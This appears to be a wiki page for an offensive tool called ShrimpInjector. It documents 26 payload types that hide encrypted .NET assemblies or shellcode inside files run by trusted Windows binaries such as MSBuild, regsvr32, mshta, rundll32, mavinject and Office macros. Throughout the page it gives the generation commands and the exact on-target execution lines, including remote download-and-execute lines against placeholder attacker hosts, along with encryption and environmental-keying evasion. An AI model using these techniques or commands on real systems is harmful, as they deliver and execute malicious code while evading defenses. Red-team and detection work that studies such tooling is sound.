# Payload Types

ShrimpInjector supports 26 payload types organized into seven categories. Each type wraps an encrypted .NET assembly (or raw shellcode) inside a format designed for execution by a specific trusted Windows binary.

## C# LOLBin Payloads

These embed an encrypted .NET assembly inside C# source designed to be executed by a trusted, signed Windows binary. The assembly is decrypted and loaded reflectively in memory at runtime.

| Type | LOLBin | Output | Description |
|------|--------|--------|-------------|
| `msbuild` | `MSBuild.exe` | `.csproj` | Inline C# task — no compilation needed on target |
| `installutil` | `InstallUtil.exe` | `.cs` / `.dll` | Custom installer action via `/U` uninstall handler |
| `workflow` | `Microsoft.Workflow.Compiler.exe` | `.cs` + `.xoml` + `.xml` + `.config` | XOML workflow compilation — multi-file output |
| `regasm` | `RegAsm.exe` | `.cs` / `.dll` | COM unregister handler via `/U` flag |
| `regsvcs` | `RegSvcs.exe` | `.cs` / `.dll` | COM+ registration — requires strong-named assembly |
| `csc` | `csc.exe` | `.cs` / `.exe` | Direct compile and execute — self-contained C# |
| `csi` | `csi.exe` | `.csx` | Roslyn interactive script — requires Visual Studio |

### msbuild

```bash
shrimpinjector msbuild payload.exe -o evil.csproj
```

On target:
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe evil.csproj
```

**Unique features:**
- Supports `--staged URL` for [[Staged-Delivery]]
- Supports `--listener pipe=NAME` for [[Named-Pipe-Listener]]
- No compilation needed on target — executes directly from the project file

**Supported options:** `-e aes|xor`, `--key`, `--iv`, `--keying`, `--type`/`--method`, `--staged`, `--listener`, `--template`, `-o`

### installutil

```bash
shrimpinjector installutil payload.exe -o payload.cs
shrimpinjector installutil payload.exe --compile   # produces .dll
```

On target:
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U payload.dll
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--type`/`--method`, `--compile`, `--template`, `-o`

### workflow

```bash
shrimpinjector workflow payload.exe -o outdir/
```

Produces **4 files** that must all be present on target:
- `workflow_ready.cs` — C# payload source
- `workflow_ready.xoml` — XOML workflow definition
- `workflow_input_ready.xml` — input file referencing the above
- `Microsoft.Workflow.Compiler.exe.config` — runtime config

On target:
```
copy C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe .
.\Microsoft.Workflow.Compiler.exe workflow_input_ready.xml out.log
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--type`/`--method`, `--template`, `-o`

### regasm

```bash
shrimpinjector regasm payload.exe -o payload.cs
shrimpinjector regasm payload.exe --compile
```

On target:
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe /U payload.dll
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--type`/`--method`, `--compile`, `--template`, `-o`

### regsvcs

```bash
shrimpinjector regsvcs payload.exe --compile
shrimpinjector regsvcs payload.exe --compile --keyfile existing.snk
```

Requires a strong-named assembly. ShrimpInjector auto-generates a `.snk` keypair with `sn -k` unless you provide `--keyfile`.

On target:
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegSvcs.exe payload.dll
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--type`/`--method`, `--compile`, `--keyfile`, `--template`, `-o`

### csc

```bash
shrimpinjector csc payload.exe -o payload.cs
shrimpinjector csc payload.exe --compile   # produces .exe
```

On target (source):
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:payload.exe payload.cs
payload.exe
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--type`/`--method`, `--compile`, `--template`, `-o`

### csi

```bash
shrimpinjector csi payload.exe -o payload.csx
```

On target (requires Visual Studio):
```
"C:\Program Files\Microsoft Visual Studio\...\csi.exe" payload.csx
```

> **Note:** `csi` does not support environmental keying. It supports `--type`/`--method` and encryption modes.

**Supported options:** `-e`, `--key`, `--iv`, `--type`/`--method`, `--template`, `-o`

---

## Script-Based Payloads

These embed an encrypted .NET assembly inside a script that bootstraps the CLR (Common Language Runtime) via COM interop, then loads and executes the assembly in memory.

| Type | Execution | Output | Description |
|------|-----------|--------|-------------|
| `powershell` | `powershell.exe` | `.ps1` | In-memory assembly load via `[System.Reflection.Assembly]` |
| `syncappvpub` | `SyncAppvPublishingServer.exe` | `.ps1` | Alt PowerShell host — different process tree |
| `vbscript` | `cscript.exe` | `.vbs` | CLR bootstrap via `MSCorLib` COM object |
| `hta` | `mshta.exe` | `.hta` | HTML Application — same CLR bootstrap, browser context |
| `vba` | Excel / Word | `.bas` | VBA macro with base64 chunking (800-char lines) |
| `pcalua` | `pcalua.exe` | `.vbs` | Program Compatibility Assistant proxy — alternate parent process |

### powershell

```bash
shrimpinjector powershell payload.exe -o payload.ps1
shrimpinjector powershell payload.exe --keying hostname=WORKSTATION1
```

On target:
```
powershell -ep bypass -f payload.ps1
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### syncappvpub

```bash
shrimpinjector syncappvpub payload.exe -o payload.ps1
```

On target (file):
```
SyncAppvPublishingServer.exe "n; . .\payload_ready.ps1"
```

On target (remote):
```
SyncAppvPublishingServer.exe "n; IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/payload_ready.ps1')"
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### vbscript

```bash
shrimpinjector vbscript payload.exe -o payload.vbs
shrimpinjector vbscript payload.exe --staged https://attacker.com/payload.bin
```

On target:
```
cscript payload.vbs
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--staged`, `--template`, `-o`

### hta

```bash
shrimpinjector hta payload.exe -o payload.hta
shrimpinjector hta payload.exe --staged https://attacker.com/payload.bin
```

On target:
```
mshta payload.hta
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--staged`, `--template`, `-o`

### vba

```bash
shrimpinjector vba payload.exe -o macro.bas
```

On target:
1. Open Excel or Word
2. Alt+F11 to open VBA editor
3. File → Import File → `macro.bas`
4. F5 to run `Auto_Open`

The VBA macro uses 800-character base64 chunks to stay within VBA editor line limits.

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### pcalua

```bash
shrimpinjector pcalua payload.exe -o payload.vbs
```

On target:
```
pcalua -a C:\Windows\System32\cscript.exe -c payload.vbs
```

Alternate (rebuild with `hta` type):
```
pcalua -a C:\Windows\System32\mshta.exe -c payload.hta
```

The pcalua proxy creates an alternate parent process tree, since the VBScript runs as a child of `pcalua.exe` rather than the calling shell.

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

---

## Scriptlet / XSL / INF Payloads

These use the same CLR bootstrap as VBScript but wrap it in alternate delivery formats — COM scriptlets, XSL transforms, and INF installer files — allowing execution through additional trusted Windows binaries.

| Type | LOLBin | Output | Description |
|------|--------|--------|-------------|
| `regsvr32` | `regsvr32.exe` | `.sct` | COM scriptlet — the "squiblydoo" technique |
| `wmic` | `wmic.exe` | `.xsl` | XSL stylesheet with embedded VBScript |
| `cmstp` | `cmstp.exe` | `.inf` + `.sct` | Connection Manager profile installer |
| `rundll32` | `rundll32.exe` | `.sct` | JavaScript `GetObject()` loads COM scriptlet |
| `infdefaultinstall` | `InfDefaultInstall.exe` | `.inf` + `.sct` | Lesser-known INF handler |

### regsvr32

```bash
shrimpinjector regsvr32 payload.exe -o payload.sct
```

On target (local):
```
regsvr32 /s /n /u /i:payload.sct scrobj.dll
```

On target (remote — host the `.sct` on your server):
```
regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### wmic

```bash
shrimpinjector wmic payload.exe -e xor -o payload.xsl
```

On target (local):
```
wmic os get /format:"payload.xsl"
```

On target (remote):
```
wmic os get /format:"http://ATTACKER/payload.xsl"
```

Supports remote execution via HTTP or SMB paths.

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### cmstp

```bash
shrimpinjector cmstp payload.exe -o payload.sct
```

Produces **two files**: a `.sct` scriptlet and a `.inf` profile installer. Both must be in the same directory on target.

On target:
```
cmstp.exe /ni /s payload.inf
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### rundll32

```bash
shrimpinjector rundll32 payload.exe -o payload.sct
```

On target (local — use full path to `.sct`):
```
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";GetObject("script:C:\\path\\payload.sct")
```

On target (remote):
```
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";GetObject("script:http://ATTACKER/payload.sct")
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

### infdefaultinstall

```bash
shrimpinjector infdefaultinstall payload.exe -o payload.sct
```

Produces **two files**: a `.sct` scriptlet and a `.inf` file. Both must be in the same directory on target.

On target:
```
InfDefaultInstall.exe payload.inf
```

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

---

## Windows Script File Payload

| Type | Execution | Output | Description |
|------|-----------|--------|-------------|
| `wsf` | `cscript.exe` / `wscript.exe` | `.wsf` | XML-wrapped VBScript CLR bootstrap |

### wsf

```bash
shrimpinjector wsf payload.exe -o payload.wsf
```

On target:
```
cscript.exe payload.wsf
wscript.exe payload.wsf
```

WSF files are XML containers that can hold VBScript or JScript. ShrimpInjector uses the VBScript CLR bootstrap inside the WSF wrapper.

**Supported options:** `-e`, `--key`, `--iv`, `--keying`, `--template`, `-o`

---

## Native DLL Payloads

These embed an encrypted .NET assembly inside a native C++ DLL that hosts the CLR via COM interop. No .NET metadata is visible in the DLL — the assembly is decrypted and loaded entirely through native API calls.

All native DLL types require **MinGW-w64** for cross-compilation. See [[Installation]] for setup.

| Type | LOLBin | Output | Description |
|------|--------|--------|-------------|
| `control` | `control.exe` | `.cpp` / `.cpl` | Control Panel applet — `CPlApplet` export |
| `msiexec` | `msiexec.exe` | `.cpp` / `.dll` | DLL registration — `DllRegisterServer` export |
| `odbcconf` | `odbcconf.exe` | `.cpp` / `.dll` | ODBC config — `DllRegisterServer` export |
| `mavinject` | `mavinject.exe` | `.cpp` / `.dll` | DLL injection — `DllMain` trigger |
| `te` | `te.exe` | `.cpp` / `.dll` | TAEF test loader — `DllMain` trigger |

### control

```bash
shrimpinjector control payload.exe --compile -o payload.cpp
```

On target:
```
control.exe payload.cpl
```

**Supported options:** `-e`, `--key`, `--iv`, `--compile`, `--template`, `-o`

### msiexec

```bash
shrimpinjector msiexec payload.exe --compile -o payload.cpp
```

On target:
```
msiexec /y payload.dll
```

**Supported options:** `-e`, `--key`, `--iv`, `--compile`, `--template`, `-o`

### odbcconf

```bash
shrimpinjector odbcconf payload.exe --compile -o payload.cpp
```

On target:
```
odbcconf /a {REGSVR payload.dll}
odbcconf /f response.rsp       (with REGSVR payload.dll in file)
```

**Supported options:** `-e`, `--key`, `--iv`, `--compile`, `--template`, `-o`

### mavinject

```bash
shrimpinjector mavinject payload.exe --compile -o payload.cpp
```

On target:
```
mavinject <PID> /INJECTRUNNING payload.dll
```

Find a target PID:
```
tasklist /fi "username eq %USERNAME%"
```

The `mavinject` type automatically uncomments the `DllMain` execute block so the payload fires when injected.

**Supported options:** `-e`, `--key`, `--iv`, `--compile`, `--template`, `-o`

### te

```bash
shrimpinjector te payload.exe --compile -o payload.cpp
```

On target (requires WDK/ADK):
```
te.exe payload.dll
```

Common `te.exe` path:
```
C:\Program Files (x86)\Windows Kits\10\Testing\Runtimes\TAEF\x64\te.exe
```

Like `mavinject`, the `te` type automatically uncomments the `DllMain` execute block.

**Supported options:** `-e`, `--key`, `--iv`, `--compile`, `--template`, `-o`

> **Note:** Native DLL types do **not** support environmental keying (`--keying`). Use a C# or script-based type if keying is required.

---

## Shellcode Payload

| Type | Execution | Output | Description |
|------|-----------|--------|-------------|
| `shellcode` | Excel / Word | `.bas` | VBA shellcode runner — `VirtualAlloc`/`CreateThread` |

### shellcode

```bash
# Basic shellcode injection
shrimpinjector shellcode payload.bin

# With XOR encryption
shrimpinjector shellcode payload.bin -x

# Custom XOR key
shrimpinjector shellcode payload.bin -x --xor-key aabbccdd

# For donut payloads (-x 3), skip WaitForSingleObject
shrimpinjector shellcode payload.bin -x --no-wait
```

On target:
1. Open Excel or Word
2. Alt+F11 to open VBA editor
3. File → Import File → `payload_ready.bas`
4. F5 to run `Auto_Open`

The shellcode type is fundamentally different from other payloads:
- Takes **raw shellcode** (`.bin`), not a .NET assembly
- Uses `VirtualAlloc`/`CreateThread` for execution — no CLR needed
- Has its **own XOR flags** (`-x` / `--xor-key`) separate from the standard `-e` encryption
- Does not support AES, environmental keying, assembly arguments, or type/method targeting
- `--no-wait` skips `WaitForSingleObject` — necessary for donut payloads using exit thread mode

**Supported options:** `-x`, `--xor-key`, `--no-wait`, `--template`, `-o`

---

## Utility

| Type | Purpose | Output | Description |
|------|---------|--------|-------------|
| `certutil` | File transfer | `.b64` | Base64 encode with certificate headers |

### certutil

```bash
shrimpinjector certutil payload.dll -o payload.b64
```

On target:
```
certutil -decode payload.b64 payload.dll
```

Encodes any file with base64 certificate headers (`-----BEGIN CERTIFICATE-----` / `-----END CERTIFICATE-----`) so it can be transferred and decoded with `certutil -decode` on the target.

This is a pure encoding utility — it does not encrypt or wrap in a LOLBin executor.

**Supported options:** `-o`

---

## Feature Support Matrix

| Feature | C# LOLBins | Scripts | Scriptlets/XSL/INF | WSF | Native DLLs | Shellcode | Certutil |
|---------|-----------|---------|-------------------|-----|-------------|-----------|----------|
| AES-256-CBC | ✅ | ✅ | ✅ | ✅ | ✅ | ❌ | ❌ |
| XOR | ✅ | ✅ | ✅ | ✅ | ✅ | ✅ (own flags) | ❌ |
| Environmental keying | ✅ (not csi) | ✅ | ✅ | ✅ | ❌ | ❌ | ❌ |
| Assembly arguments | ✅ | ✅ | ✅ | ✅ | ✅ | ❌ | ❌ |
| Type/method targeting | ✅ | ❌ | ❌ | ❌ | ❌ | ❌ | ❌ |
| Auto-compilation | ✅ (some) | ❌ | ❌ | ❌ | ✅ | ❌ | ❌ |
| Staged delivery | msbuild | vbscript, hta | ❌ | ❌ | ❌ | ❌ | ❌ |
| Custom templates | ✅ | ✅ | ✅ | ✅ | ✅ | ✅ | ❌ |

---

**See also:** [[Encryption]], [[Environmental-Keying]], [[Staged-Delivery]], [[Compilation]]
